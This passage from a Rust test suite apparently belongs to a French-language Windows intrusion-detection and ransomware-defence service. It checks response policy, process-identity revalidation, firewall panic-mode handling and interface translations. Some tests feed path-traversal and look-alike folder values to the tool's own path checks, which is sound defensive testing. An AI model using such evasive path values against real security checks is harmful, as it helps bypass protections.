    assert_eq!(e(Some("{mal forme")), (true, 0), "mal formé");
    let mut h = Historique::default();
    h.noter(crate::politique::Genre::Suspension, "a", S0);
    assert_eq!(e(Some(&serde_json::to_string(&h).unwrap())), (false, 1));
    // À l'usage : aucune action automatique, une seule alerte (relecture de #110, F6)
    let (a, b) = p(Some("{mal forme"));
    assert!(matches!(a, Passage::Retenue { alerte: Some(_), .. }), "{a:?}");
    assert!(matches!(b, Passage::Retenue { alerte: None, .. }), "{b:?}");
    assert_eq!(p(None).0, Passage::Passe, "lecture refusée : la garde repart en mémoire");
    assert_eq!(p(Some("{}")).0, Passage::Passe);
    let h: Historique = serde_json::from_str(&serde_json::to_string(&{ let mut x = Historique::default(); x.noter(crate::politique::Genre::BlocageIps, "c", S0); x.decision_humaine("d", Some("e".into()), S0); x }).unwrap()).unwrap();
    assert_eq!((h.traces.len(), h.humaines.len()), (1, 1), "aller-retour");
    assert!(serde_json::to_string(&h).unwrap().contains("\"Traces\""), "noms du format");
    torturer_texte(r#"{"Traces":[{"T":1,"Genre":"Suspension","Cible":"c"}],"Humaines":[{"Cible":"c","Empreinte":null,"Jusqua":2}],"PauseListes":1}"#, &mut |t| { let _ = serde_json::from_str::<Historique>(t); });
}

/// Aucun module n'appelle une action de réponse sans passer par `execution` ; la décision est appelée dans chaque chemin
#[test]
fn structure_aucun_appel_direct_aux_actions() {
    let dossier = concat!(env!("CARGO_MANIFEST_DIR"), "/src");
    let mut lus = 0;
    for f in std::fs::read_dir(dossier).unwrap().map(|e| e.unwrap().path()) {
        let nom = f.file_name().unwrap().to_string_lossy().to_string();
        if !nom.ends_with(".rs") || ["execution.rs", "tests.rs", "tests_detection.rs"].contains(&nom.as_str()) {
            continue;
        }
        lus += 1;
        let s = std::fs::read_to_string(&f).unwrap();
        for appel in ["reponse::tuer(", "reponse::suspendre(", "reponse::isoler_programme(", "reponse::panique(", "blocage::ajouter_regle("] {
            assert!(!s.contains(appel), "{nom} appelle {appel}");
        }
    }
    assert!(lus > 30, "{lus} modules lus");
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("self.bloquer_ip_auto(&a, Genre::BlocageListe, ip,"), "listes");
    assert!(m.contains("politique::decider(Action::BloquerIp, Declencheur::Automatique(SourceAuto::Ips), &contexte)"), "IPS : décision en aval de l'IDS");
    assert!(m.contains("politique::passer(Genre::BlocageIps, &ip,"), "IPS : garde");
    assert!(m.contains("politique::passer(Genre::BlocageListe, ip,"), "listes : garde");
    assert!(m.contains("politique::noter(genre, ip);"), "traces");
    assert!(m.contains("if r.ok && humaine {\n                    politique::decision_humaine(cible, None);"), "déblocage");
    assert!(m.contains("decidee == Action::Reprendre && politique::suspendu_automatiquement(&chemin)"), "reprise");
    let v = include_str!("vol_donnees.rs").replace("\r\n", "\n");
    assert!(v.contains("politique::decider(Action::Suspendre, Declencheur::Automatique(SourceAuto::Leurre), &contexte)"), "leurre");
    assert!(v.contains("politique::passer(genre_leurre(pid, programme), programme,"), "leurre : garde");
    let (chemin_lu, signature_lue) = (v.find("if !crate::politique::installe_dans(programme, &dossiers)").unwrap(), v.find("crate::natif::signataire_a_echeance(programme), Ok(Some(_))").unwrap());
    assert!(chemin_lu < signature_lue, "S110-15");
    assert!(v.contains("matches!(crate::natif::signataire_a_echeance(programme), Ok(Some(_)))"), "signature illisible : non signé");
    assert!(v.contains("[\"ProgramFiles\", \"ProgramFiles(x86)\", \"ProgramW6432\"]"), "dossiers");
    assert!(v.contains("crate::politique::noter_suspension(&programme, crate::natif::empreinte_a_echeance(&programme).ok().flatten(), pid, creation);"), "leurre : trace, empreinte, heure de création, registre (S115-06)");
    let p = include_str!("politique.rs").replace("\r\n", "\n");
    assert!(p.contains("e.h.noter_avec(Genre::Suspension, chemin, empreinte, Some(creation), t);\n        e.h.ouvrir(Sorte::SuspensionAuto, chemin, Some(pid), Some(creation), t);\n        enregistrer(e);"), "S115-06 : une écriture");
    assert!(m.contains("politique::ouvrir(politique::Sorte::Quarantaine, c.cible.as_deref().unwrap_or(\"\"), None, None);"), "6.4b : quarantaine");
    assert_eq!(m.matches("politique::clore(&[politique::Sorte::Quarantaine], Some(&o), None, politique::EtatAction::Levee);").count(), 2, "6.4b : restauration, et repli");
    assert_eq!(m.matches("politique::ouvrir(politique::Sorte::BlocageManuel, c.ip.as_deref().unwrap_or(\"\"), None, None);").count(), 2, "6.4b : blocage d'IP, par « bloquerIp » et par « bloquer » sans domaine");
    assert!(m.contains("politique::ouvrir(politique::Sorte::BlocageManuel, n, None, None);"), "6.4b : blocage de domaine");
    assert!(m.contains("clore(&[politique::Sorte::BlocageManuel], Some(cible), None, politique::EtatAction::Levee);\n        Reponse::ok(format!(\"{cible} débloqué.\"))"), "6.4b : déblocage, clos après le succès (S116-03)");
    let (hosts_ecrit, manuels_clos) = (m.find("if let Err(e) = blocage::ecrire_bloc_hosts(&[]) {").unwrap(), m.find("politique::clore(&[politique::Sorte::BlocageManuel], None, None, politique::EtatAction::Levee);").unwrap());
    assert!(hosts_ecrit < manuels_clos, "6.4b : tout débloquer, blocages manuels clos après le fichier hosts (audit de #116)");
    assert!(m.contains("politique::clore(&[politique::Sorte::Isolation], None, None, politique::EtatAction::Levee);"), "6.4b : tout débloquer, isolations");
    assert!(m.contains("self.blocages = restants;"), "relecture de #116 : la liste en mémoire garde le blocage si hosts est refusé");
    // PR 6.5 : PowerShell du mode panique hors du verrou ; reponse::panique ne le lance plus
    let canal = include_str!("canal.rs").replace("\r\n", "\n");
    assert!(canal.contains("let prealable = crate::moniteur::preparer(&c);\n                let r = moniteur.lock().unwrap().executer(c, partage, prealable);"), "6.5 : préparé avant le verrou");
    let r = include_str!("reponse.rs").replace("\r\n", "\n");
    let corps = &r[r.find("pub fn panique(").unwrap()..];
    let corps = &corps[..corps.find("\n}\n").unwrap()];
    assert!(!corps.contains("epargnees()"), "6.5 : aucune résolution sous le verrou");
    assert!(m.contains("self.ajouter_alerte_brute(alerte_panique(activer, &e, reponse::etat_panique()), None);"), "6.5 : échec du mode panique alerté");
    assert!(m.contains("panique: reponse::etat_panique() != reponse::EtatPanique::Inactive,"), "6.5 : état effectif publié");
    assert!(m.contains("blocage::supprimer_groupe(true); //"), "relecture de #117, Q2 : tout débloquer garde le mode panique");
    assert!(m.contains("(n, blocage::supprimer_groupe_detail())"), "--nettoyer retire tout");
    let (garde, tout) = (crate::blocage::commande_suppression_groupe(true), crate::blocage::commande_suppression_groupe(false));
    assert_eq!(garde, "Get-NetFirewallRule -Group 'deR4Tizer' -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -notlike 'deR4Tizer PANIQUE (*' } | Remove-NetFirewallRule", "Q2 : filtre");
    assert_eq!(tout, "Get-NetFirewallRule -Group 'deR4Tizer' -ErrorAction SilentlyContinue | Remove-NetFirewallRule", "--nettoyer");
    assert!(m.contains("if !crate::reponse::commande_panique_en_cours() {\n                        let generation = crate::reponse::generation_panique();"), "P1 : alerte au passage à incertaine, hors d'une commande (audit de #117)");
    assert!(m.contains("&& crate::reponse::lecture_publiable(generation, crate::reponse::generation_panique(), crate::reponse::commande_panique_en_cours())"), "relecture de #118 : commande commencée et finie pendant la lecture");
    // B1 (relecture de #119) : le premier relevé est vu par le bloc du mode panique, et n'est quitté qu'après lui
    let f = &m[m.find("let mut premier_releve = true;").expect("premier_releve")..];
    let (lu, alerte, fin) = (f.find("let avant = etat_avant_releve(premier_releve, crate::reponse::etat_panique());").unwrap(),
        f.find("m.lock().unwrap().ajouter_alerte_brute(alerte_panique_incertaine(), None);").unwrap(), f.find("premier_releve = false;").unwrap());
    assert!(lu < alerte && alerte < fin, "premier relevé : lu, alerté, puis seulement quitté");
    assert_eq!(f.matches("premier_releve = false;").count(), 1);
    // Démarrage : aucune requête au pare-feu avant que le service se déclare démarré (échecs 1920 en VM)
    let demarrer = &m[m.find("pub fn demarrer(console: bool)").unwrap()..];
    let demarrer = &demarrer[..demarrer.find("std::thread::Builder::new().name(\"sante\".into())").unwrap()];
    assert!(demarrer.contains("crate::reponse::etat_provisoire_panique();"), "état provisoire au démarrage");
    assert!(!demarrer.contains("rafraichir_etat_panique()"), "pas de lecture du pare-feu au démarrage");
    // Ni l'état du pare-feu du diagnostic d'exposition (relecture de #148, D1) : None jusqu'au premier passage
    for lecture in ["etat_parefeu_windows", "INetFwPolicy2", "politique()"] {
        assert!(!demarrer.contains(lecture), "pas de lecture du pare-feu au démarrage : {lecture}");
    }
    assert!(!demarrer.contains("relancer_lecture_parefeu"), "pas de lecture du pare-feu lancée au démarrage");
    assert!(m.contains("let chemin = match reponse::chemin_final_a_isoler(c.cible.as_deref().unwrap_or(\"\")) {"), "6.6 : isolation sur le chemin final");
    let (autorisee, ouverte) = (m.find("let a = match autorisation_humaine(Action::Isoler) {").unwrap(), m.find("let chemin = match reponse::chemin_final_a_isoler(").unwrap());
    assert!(autorisee < ouverte, "relecture de #118, R1 : autorisation avant toute ouverture");
    assert!(m.contains("if detournees_signalees.insert((cible.clone(), vers.clone())) {"), "S118-01 : revérification, une alerte par détournement");
    assert!(!m.contains("retirer_isolation_detournee"), "relecture de #118, D2 : une isolation n'est jamais levée automatiquement");
    assert!(m.contains("let (n, alerter) = compter_illisible(illisibles.get(&cible).copied().unwrap_or(0), etat == reponse::EtatIsolation::Illisible);")
        && m.contains("m.lock().unwrap().ajouter_alerte_brute(alerte_isolation_non_verifiable(&cible), None);"), "audit de #119 : illisible répété, dit");
    let bloc = &m[m.find("let etat = reponse::verifier_isolation(&cible);").unwrap()..];
    let bloc = &bloc[..bloc.find("tours = tours.wrapping_add(1);").unwrap()];
    for interdit in ["liberer_programme", "politique::clore", "blocages.retain", "debloquer"] {
        assert!(!bloc.contains(interdit), "D2 : {interdit} dans la revérification");
    }
    assert!(m.contains("                    if tours % 10 == 0 {"), "S118-01 : toutes les 5 min");
    assert!(include_str!("natif.rs").contains("let options = FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAGS_AND_ATTRIBUTES(0x0011_0000)"), "R1 : SQOS");
    let r = include_str!("reponse.rs").replace("\r\n", "\n");
    assert!(r.contains("if *actif != Some(true) {\n                    let _ = pf.0.put_FirewallEnabled(*profil, VARIANT_TRUE);"), "audit de #117 : profil illisible réactivé");
    assert!(r.contains("COMMANDE_PANIQUE.store(true, std::sync::atomic::Ordering::SeqCst);\n    let _en_cours = EnCours;\n    let p = politique()"), "drapeau posé avant toute action");
    assert!(m.contains("for a in politique::echeances(&natif::processus_actif) {"), "6.4 : relances dans le cycle, processus arrêté vu comme tel");
    assert!(m.contains("Action::Suspendre => politique::ouvrir(politique::Sorte::Suspension, &chemin, Some(pid), Some(creation)),"), "6.4 : suspension manuelle");
    assert!(m.contains("Action::Reprendre => politique::clore(&suspensions, None, Some((pid, creation)), politique::EtatAction::Levee),"), "6.4 : reprise");
    assert!(m.contains("politique::ouvrir(politique::Sorte::Isolation, &chemin, None, None);"), "6.4 : isolation");
    assert!(m.contains("clore(&[politique::Sorte::Isolation], Some(cible), None, politique::EtatAction::Levee);"), "6.4 : libération");
    assert!(m.contains("politique::ouvrir(politique::Sorte::Panique, \"poste\", None, None);"), "6.4 : panique");
    assert!(m.contains("politique::clore(&[politique::Sorte::Panique], None, None, politique::EtatAction::Levee);"), "6.4 : fin de panique");
    assert!(m.contains("Duration::from_secs(duree_blocage_auto(genre))"), "D6-4 : 24 h pour l'IPS");
    assert!(m.contains("if poser_echeances_manquantes(&mut self.blocages,"), "S109-04");
    let (poussee, notee) = (v.find("file.lock().unwrap().push(alerte);").unwrap(), v.find("crate::politique::noter_suspension(").unwrap());
    assert!(poussee < notee, "l'alerte avant l'écriture de l'historique (S110-04)");
    assert!(v.contains("if deja { (true, None) } else if tentee { suspension_leurre("), "S110-02");
    assert!(v.contains("Attendu::Leurre { avant: crate::hygiene::heure_evenement(&xml), chemin: programme.clone() }"), "6.3 : identité du leurre");
    assert!(m.contains("let attendu = reponse::Attendu::Exacte { creation };"), "6.3 : identité de la commande");
    assert!(m.contains("politique::empreinte_suspension(&chemin, creation)\n"), "S110-05, S113-06");
    // S110-06 : l'exception de 7 jours passe par `exception_permise`, avant de lire l'empreinte
    let (filtre, empreinte) = (m.find("if politique::exception_permise(&chemin, &crate::natif::dossier_windows()) {").expect("S110-06"),
        m.find("politique::empreinte_suspension(&chemin, creation)\n").unwrap());
    assert!(filtre < empreinte, "S110-06 : filtre avant l'empreinte");
    assert!(m.contains("Ok(()) if sans_exception => Reponse::ok("), "S110-06 : dit à l'administrateur");
    assert!(m.contains("if *p == pid { Some((pid, racine.clone())) }"), "relecture de #113, J1 : la racine garde l'identité montrée jusqu'à l'action");
    assert!(m.contains("if n == 0 {\n                    return Reponse::erreur(premiere_erreur.unwrap_or_else("), "P3, P5 : aucun arrêt, pas un succès, et le premier motif");
    assert!(v.contains("(false, Some(format!(\"échec : {e}\")))"), "S113-01 : l'alerte dit l'échec");
    assert!(include_str!("politique.rs").contains("e.h.noter_avec(Genre::Suspension, chemin, empreinte, Some(creation), t);"), "S113-06 : la trace porte l'heure de création");
    assert!(m.contains("if !reponse::meme_processus(&racine, natif::creation_processus(pid), \"\") {"), "6.3 : racine de la chaîne");
    assert!(m.contains("filter(|(p, i)| match execution::tuer(&a, *p, i) {"), "6.3 : descendants, identité relevée à la décision");
    assert!(v.contains("leurre_connu_garanti(chemin, &d, &|e| signe_par(chemin, e), &|c| crate::politique::ferme_en_ecriture(c, &racines), &|| crate::natif::compte_privilegie(pid) == Some(true))"), "S113-10 : dossier fermé en production, droits et compte contrôlés");
    assert!(v.contains("Passage::Passe => match crate::execution::suspendre(&a, pid, attendu, true) {"), "6.3 : le leurre passe l'identité");
    let rp = include_str!("reponse.rs").replace("\r\n", "\n");
    assert!(rp.contains("agir(pid, attendu, PROCESS_TERMINATE, true,") && rp.contains("agir(pid, attendu, PROCESS_SUSPEND_RESUME, suspendre,"), "6.3 : action par le handle, contrôle critique pour tuer et suspendre");
    assert!(rp.contains("if !meme_processus(attendu, p.creation(), &chemin) {\n        return Err(IDENTITE_CHANGEE.into());"), "6.3 : comparaison sur le handle, échec fermé");
    assert!(!rp.contains("OpenProcess(PROCESS_TERMINATE") && !rp.contains("OpenProcess(PROCESS_SUSPEND_RESUME"), "6.3 : aucune seconde ouverture");
    assert!(v.contains("dire_retenue(&mut alerte, &r);"), "F6 : l'alerte dit la retenue");
    // Relecture de #110, P3 : un chemin humain de plus se voit ici
    let humains: usize = [("moniteur", m.as_str()), ("vol_donnees", v.as_str())].iter().map(|(_, s)| s.matches("Declencheur::Humain").count()).sum();
    assert_eq!(humains, 1, "autorisation_humaine seulement");
    assert_eq!(include_str!("main.rs").matches("Declencheur::Humain").count(), 1, "--test-reponse");
    assert!(m.contains("self.ajouter_alerte_action(crate::regles::RES_001, \"Critique\", &f, format!(\"{}{action}\", f.raisons), bloquee);"), "F1");
    assert!(m.contains("bloquee = true;"), "F1");
    assert_eq!(m.matches("if politique::retenue_a_journaliser(&mut self.retenues_siem,").count(), 2, "F2 : listes et IPS");
    assert!(!include_str!("ids.rs").contains("politique::"), "IDS gelé");
    assert!(!include_str!("politique.rs").contains("pause_suspensions"), "décision du mainteneur");
    // Relecture de #109, P7 : le chargement calcule bien le critère de levée
    assert!(include_str!("menaces.rs").contains("m.niveau3_complet = niveau3_complet(&infos.sources);"));
}

#[test]
fn blocage_pose_automatiquement_seulement_par_le_service() {
    use crate::commun::Blocage;
    use crate::moniteur::blocage_pose_automatiquement as auto;
    let b = |t: &str, r: &str, e: &str| Blocage { type_: t.into(), cible: "c".into(), raison: r.into(), date: String::new(), expire: e.into() };
    assert!(auto(&b("parefeu", "blocage automatique : Feodo", "2099-01-01 00:00:00")));
    assert!(auto(&b("parefeu", "blocage automatique : Feodo", "")), "échéance non écrite");
    assert!(auto(&b("parefeu", "IPS : règle 9", "2099-01-01 00:00:00")), "IPS");
    assert!(!auto(&b("parefeu", "blocage manuel", "")));
    assert!(!auto(&b("programme", "blocage automatique", "x")), "autre type");
}

/// Relecture de #110, F1 : un blocage différé par la garde a sa propre alerte, le reste garde sa clé
#[test]
fn garde_blocage_differe_a_son_alerte() {
    use crate::moniteur::cle_flux as c;
    assert_ne!(c("Critique", "p", "n", "1.2.3.4", true), c("Critique", "p", "n", "1.2.3.4", false));
    assert_eq!(c("Critique", "p", "n", "1.2.3.4", false), "Critique|p|n|1.2.3.4", "clé inchangée sans action");
}

/// Relecture de #110, F2 : une ligne par cible et par motif et par heure, mémoire bornée
#[test]
fn garde_retenue_journalisee_une_fois_par_heure() {
    use crate::politique::retenue_a_journaliser as j;
    let mut v = std::collections::HashMap::new();
    assert!(j(&mut v, "a", S0));
    assert!(!j(&mut v, "a", S0 + 3599));
    assert!(j(&mut v, "b", S0 + 1), "une autre cible ou un autre motif");
    assert!(j(&mut v, "a", S0 + 3600), "une heure après");
    for i in 0..5000 {
        j(&mut v, &format!("x{i}"), S0 + 3600);
    }
    assert!(v.len() <= 500, "{}", v.len());
    // Relecture de #110, H1 : table pleine de cibles récentes, aucune ligne de plus à chaque cycle
    let mut v = std::collections::HashMap::new();
    let lignes: usize = (0..20u64).map(|c| (0..600).filter(|i| j(&mut v, &format!("c{i}"), S0 + c * 5)).count()).sum();
    assert!(lignes <= 500, "{lignes}");
    assert!(j(&mut v, "nouvelle", S0 + 3600), "une heure après, la table se vide");
}

/// Décision du mainteneur (audit de #110, S110-11) : seuil pour un programme signé installé dans Program Files seulement
#[test]
fn garde_seuil_seulement_pour_program_files() {
    use crate::politique::{genre_suspension as g, Genre::*, Historique, Passage};
    let d = [r"C:\Program Files".to_string(), r"C:\Program Files (x86)\".to_string()];
    assert_eq!(g(r"C:\Program Files\Editeur\app.exe", true, &d), Suspension);
    assert_eq!(g(r"c:\program files (x86)\editeur\APP.EXE", true, &d), Suspension, "sans la casse, barre finale tolérée");
    assert_eq!(g(r"C:\Program Files\Editeur\app.exe", false, &d), SuspensionSansSeuil, "non signé");
    assert_eq!(g(r"C:\Users\x\app.exe", true, &d), SuspensionSansSeuil, "profil");
    assert_eq!(g(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", true, &d), SuspensionSansSeuil, "binaire Windows");
    assert_eq!(g(r"C:\Program Files\PowerShell\7\pwsh.exe", true, &d), SuspensionSansSeuil, "interpréteur installé");
    assert_eq!(g(r"C:\Program Files\Python\PYTHON.EXE", true, &d), SuspensionSansSeuil, "sans la casse");
    assert_eq!(g(r"C:\Program Files Evil\app.exe", true, &d), SuspensionSansSeuil, "dossier voisin");
    assert_eq!(g(r"C:\Program Files\..\Users\x\app.exe", true, &d), SuspensionSansSeuil, "remontée");
    assert_eq!(g(r"C:\Program Files\app.exe", true, &[String::new()]), SuspensionSansSeuil, "variable vide");
    assert_eq!(g(r"\\serveur\partage\app.exe", true, &[String::new()]), SuspensionSansSeuil, "variable vide, chemin réseau");
    assert_eq!(g(r"C:\Program Files\Editeur\mypython.exe", true, &d), Suspension, "le nom entier, pas une partie");
    // Sans seuil : la 4e, la 100e passent ; la décision humaine reste, et les traces comptent pour une reprise
    let mut h = Historique::default();
    for i in 0..100u64 {
        assert_eq!(h.examiner(SuspensionSansSeuil, r"C:\m.exe", S0 + i * 4000, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(Suspension, r"C:\m.exe", S0 + i * 4000);
    }
    assert!(h.suspendu_automatiquement(r"C:\m.exe", S0 + 396_000));
    h.decision_humaine(r"C:\m.exe", Some("aa".into()), S0 + 400_000);
    let mut meme = || Some("aa".to_string());
    assert!(matches!(h.examiner(SuspensionSansSeuil, r"C:\m.exe", S0 + 400_001, &mut meme), Passage::Retenue { .. }), "décision humaine");
}

/// Relecture de #110, P7 : un BOM, tel qu'un éditeur en ajoute, ne coupe pas la réponse
#[test]
fn garde_historique_avec_bom() {
    use crate::politique::etat_initial_test as e;
    assert_eq!(e(Some("\u{feff}{}")), (false, 0));
}

/// Audit de #110, S110-02 : un même processus ne consomme qu'une place, un PID réutilisé repasse par la garde
#[test]
fn garde_processus_deja_suspendu() {
    use crate::vol_donnees::deja_suspendu as d;
    use std::time::{Duration, Instant};
    let mut m = std::collections::HashMap::new();
    let t = Instant::now();
    assert!(!d(&mut m, 7, 100, t));
    m.insert(7, (100, t));
    assert!(d(&mut m, 7, 100, t + Duration::from_secs(59)), "même processus, événements en file");
    assert!(!d(&mut m, 7, 101, t + Duration::from_secs(1)), "PID réutilisé");
    assert!(!d(&mut m, 8, 100, t + Duration::from_secs(1)), "un autre PID");
    assert!(!d(&mut m, 7, 100, t + Duration::from_secs(60)), "une minute après, après une reprise par exemple");
    assert!(m.is_empty(), "mémoire bornée");
}

/// Relecture de #110, F6 : l'alerte dit la retenue, et sa clé diffère de celle de l'alerte « suspendu » du même programme
#[test]
fn garde_alerte_leurre_dit_la_retenue() {
    use crate::vol_donnees::{alerte_leurre_touche as a, dire_retenue};
    let long = format!(r"C:\Users\{}\mal.exe", "x".repeat(80));
    let s = a(7, &long, "leurre.docx", false, true);
    let mut r = a(7, &long, "leurre.docx", false, false);
    assert_eq!(r.niveau, "Critique");
    dire_retenue(&mut r, "motif");
    assert!(r.raisons.starts_with("Suspension automatique non faite (motif)"), "{}", r.raisons);
    assert!(r.raisons.contains("RANÇONGICIEL PROBABLE"), "l'alerte d'origine reste");
    assert_ne!(s.raisons.chars().take(40).collect::<String>(), r.raisons.chars().take(40).collect::<String>(), "clé de déduplication");
}

#[test]
fn garde_empreinte_lue_seulement_si_utile() {
    use crate::politique::{empreinte_utile_test as u, Historique};
    let mut h = Historique::default();
    assert!(!u(&h, r"C:\P.exe", S0));
    h.decision_humaine(r"C:\P.exe", Some("aa".into()), S0);
    h.decision_humaine("203.0.113.5", None, S0);
    assert!(u(&h, r"c:\p.exe", S0 + 1));
    assert!(!u(&h, "203.0.113.5", S0 + 1), "adresse : pas d'empreinte");
    assert!(!u(&h, r"C:\P.exe", S0 + 604_800), "échue");
}

// ------------------------------------------------------------ phase 6, PR 6.3 : identité revalidée

#[test]
fn identite_heure_de_creation_differente_refusee() {
    use crate::reponse::{meme_processus as m, Attendu::*};
    let a = Exacte { creation: 100 };
    assert!(m(&a, Some(100), r"C:\P.exe"));
    assert!(!m(&a, Some(101), r"C:\P.exe"), "PID réutilisé");
    assert!(!m(&a, Some(99), r"C:\P.exe"));
    assert!(!m(&a, None, r"C:\P.exe"), "heure illisible");
}

/// Décision du mainteneur (audit de #113, S113-01, S113-02) : un programme renommé, ou à chemin illisible, reste visé
#[test]
fn identite_chemin_montre_pas_compare() {
    use crate::reponse::{meme_processus as m, Attendu::*};
    assert!(m(&Exacte { creation: 100 }, Some(100), r"C:\Autre.exe"), "renommé");
    assert!(m(&Exacte { creation: 100 }, Some(100), ""), "chemin illisible");
    let l = Leurre { avant: Some(100), chemin: r"C:\P.exe".into() };
    assert!(m(&l, Some(50), r"C:\Autre.exe"), "renommé avant de toucher le leurre");
    assert!(m(&l, Some(50), ""), "chemin de plus de 1 024 caractères");
}

#[test]
fn identite_leurre_processus_cree_apres_l_evenement_refuse() {
    use crate::reponse::{meme_processus as m, Attendu::*};
    let a = Leurre { avant: Some(100), chemin: r"C:\P.exe".into() };
    assert!(m(&a, Some(100), r"C:\P.exe"));
    assert!(m(&a, Some(50), r"c:\p.exe"));
    assert!(!m(&a, Some(101), r"C:\P.exe"), "créé après l'événement");
    assert!(!m(&a, None, r"C:\P.exe"));
    let sans = Leurre { avant: None, chemin: r"C:\P.exe".into() };
    assert!(m(&sans, Some(u64::MAX), r"c:\p.EXE"), "heure de l'événement illisible : le chemin, sans la casse");
    assert!(!m(&sans, Some(1), r"C:\Q.exe"));
    assert!(!m(&Leurre { avant: None, chemin: String::new() }, Some(1), ""), "aucun indice");
}

#[test]
fn identite_heure_evenement() {
    use crate::hygiene::heure_evenement as h;
    let z = crate::commun::secondes_utc("2027-01-15T08:00:00Z").unwrap() as u64;
    let exacte = (z + 1 + 11_644_473_600) * 10_000_000;
    assert_eq!(h("<TimeCreated SystemTime='2027-01-15T08:00:00.1234567Z'/>"), Some(exacte));
    assert_eq!(h("<TimeCreated SystemTime=\"2027-01-15T08:00:00.1234567Z\"/>"), Some(exacte), "guillemets doubles");
    assert_eq!(h("<TimeCreated SystemTime='2027-01-15T08:00:00Z'/>"), Some(exacte));
    assert_eq!(h("<Event/>"), None);
    assert_eq!(h("<TimeCreated SystemTime='illisible'/>"), None);
    assert_eq!(h("<TimeCreated SystemTime='"), None, "fin de texte");
    torturer_texte("<TimeCreated SystemTime='2027-01-15T08:00:00.1234567Z'/>", &mut |t| { let _ = h(t); });
}

#[test]
fn identite_exigee_par_la_validation() {
    use crate::commun::Commande;
    use crate::validation::valider as v;
    for action in ["tuer", "suspendre", "reprendre", "tuerChaine"] {
        let c = |chemin: Option<&str>, creation: Option<u64>| Commande { action: Some(action.into()), cible: Some("1234".into()), chemin: chemin.map(String::from), creation, ..Default::default() };
        assert!(v(&c(Some(r"C:\P.exe"), Some(5))).is_ok(), "{action}");
        assert!(v(&c(None, Some(5))).is_err(), "{action} : sans chemin");
        assert!(v(&c(Some(r"C:\P.exe"), None)).is_err(), "{action} : sans heure");
        assert!(v(&c(Some(r"C:\P.exe"), Some(0))).is_err(), "{action} : heure nulle");
        assert!(v(&c(Some("a\u{85}b"), Some(5))).is_ok(), "{action} : nom piégé, le programme doit rester arrêtable (S113-08)");
        assert!(v(&c(Some(&"x".repeat(1025)), Some(5))).is_err(), "{action} : trop long");
        assert!(v(&c(Some(&"é".repeat(1024)), Some(5))).is_ok(), "{action} : compté en caractères");
    }
}

#[test]
fn identite_empreinte_notee_a_la_suspension() {
    use crate::politique::{Genre::*, Historique};
    let mut h = Historique::default();
    assert_eq!(h.empreinte_suspension(r"C:\P.exe", 10), None);
    h.noter_avec(Suspension, r"C:\P.exe", Some("aa".into()), Some(10), S0);
    h.noter_avec(Suspension, r"C:\P.exe", Some("bb".into()), Some(20), S0 + 1);
    h.noter_avec(Suspension, r"C:\P.exe", Some("b2".into()), Some(20), S0 + 2);
    h.noter_avec(BlocageListe, r"C:\P.exe", Some("cc".into()), Some(20), S0 + 3);
    assert_eq!(h.empreinte_suspension(r"c:\p.exe", 10), Some("aa".into()), "S113-06 : celle de ce processus, pas la dernière du chemin");
    assert_eq!(h.empreinte_suspension(r"c:\p.exe", 20), Some("b2".into()), "la plus récente, et pas un autre genre");
    assert_eq!(h.empreinte_suspension(r"c:\p.exe", 30), None, "processus jamais suspendu à ce chemin");
    assert_eq!(h.empreinte_suspension(r"C:\Q.exe", 10), None);
    let lu: Historique = serde_json::from_str(r#"{"Traces":[{"T":1,"Genre":"Suspension","Cible":"c"}]}"#).unwrap();
    assert_eq!(lu.traces[0].empreinte, None, "historique d'avant cette version");
}

#[test]
fn garde_signature_lue_seulement_dans_program_files() {
    use crate::politique::installe_dans as i;
    let d = [r"C:\Program Files".to_string()];
    assert!(i(r"c:\program files\a.exe", &d));
    assert!(!i(r"C:\Users\a.exe", &d));
    assert!(!i(r"C:\Program Files\..\a.exe", &d));
    assert!(!i(r"C:\Program Files Evil\a.exe", &d));
    assert!(!i(r"\\s\a.exe", &[String::new()]));
}

// ------------------------------------------------------------ audit de #113, S113-10 : logiciel connu usurpé

fn dossiers_de_test() -> crate::vol_donnees::DossiersFermes {
    crate::vol_donnees::DossiersFermes {
        arbres: vec![r"C:\Program Files".into(), r"C:\Program Files (x86)\".into(), r"C:\ProgramData\Microsoft\Windows Defender\Platform".into(), String::new()],
        directs: vec![r"C:\Windows\System32".into(), r"C:\Windows\SysWOW64".into()],
    }
}

#[test]
fn textes_du_service_traduits_dans_l_interface_lot1() {
    // Revue de l'auditeur du 2026-11-21, point 3 (premier lot) : conseils et noms des techniques de mitre.rs traduits par
    // la table de l'interface (un texte Rust retouché sans sa traduction fait échouer ce test, jamais l'affichage en
    // silence) ; identifiants de collecte jamais affichés bruts ; plus de « clic droit » ; Sysmon facultatif hors du bandeau
    let m = include_str!("mitre.rs");
    let langue = include_str!("../../src/Langue.cs");
    // Même échappement côté C# : guillemet et barre oblique inverse
    let traduit = |fr: &str| langue.contains(&format!("{{ \"{}\", \"", fr.replace('\\', "\\\\").replace('"', "\\\"")));
    let re = regex::Regex::new(r#"\(&\[[^\]]*\],\s*"((?:[^"\\]|\\.)*)"\)"#).unwrap();
    let mut n = 0;
    for c in re.captures_iter(m) {
        let fr = c[1].replace("\\\\", "\\");
        assert!(traduit(&fr), "conseil sans traduction dans Langue.cs : {fr}");
        n += 1;
    }
    assert!(n >= 28, "conseils de mitre.rs lus : {n}");
    // Couverture ATT&CK, lot 2 : chaque technique nommée a sa traduction, libellé par libellé (L.Mitre)
    for (id, _) in crate::mitre::NOMS {
        let l = crate::mitre::libelle(id);
        assert!(traduit(&l), "technique sans traduction dans Langue.cs : {l}");
    }
    assert!(!m.contains("clic droit") && !m.contains("onglet "), "conseils de l'ancienne interface");
    // Clés en double : le dictionnaire de l'interface lèverait une exception au démarrage
    let cles = regex::Regex::new(r#"\{ "((?:[^"\\]|\\.)*)", ""#).unwrap();
    let mut vues = std::collections::HashSet::new();
    for c in cles.captures_iter(langue) {
        assert!(vues.insert(c[1].to_string()), "clé en double dans Langue.cs : {}", &c[1]);
    }
    // Chaque collecte a un nom lisible
    let commun = include_str!("../../src/Commun.cs");
    let noms = &commun[commun.find("static readonly Dictionary<string, string> Noms").unwrap()..];
    let noms = &noms[..noms.find("};").unwrap()];
    for c in crate::collectes::TOUTES {
        assert!(noms.contains(&format!("{{ \"{}\", \"", c.id())), "collecte sans nom lisible : {}", c.id());
    }
    let f = include_str!("../../src/Fluent.cs");
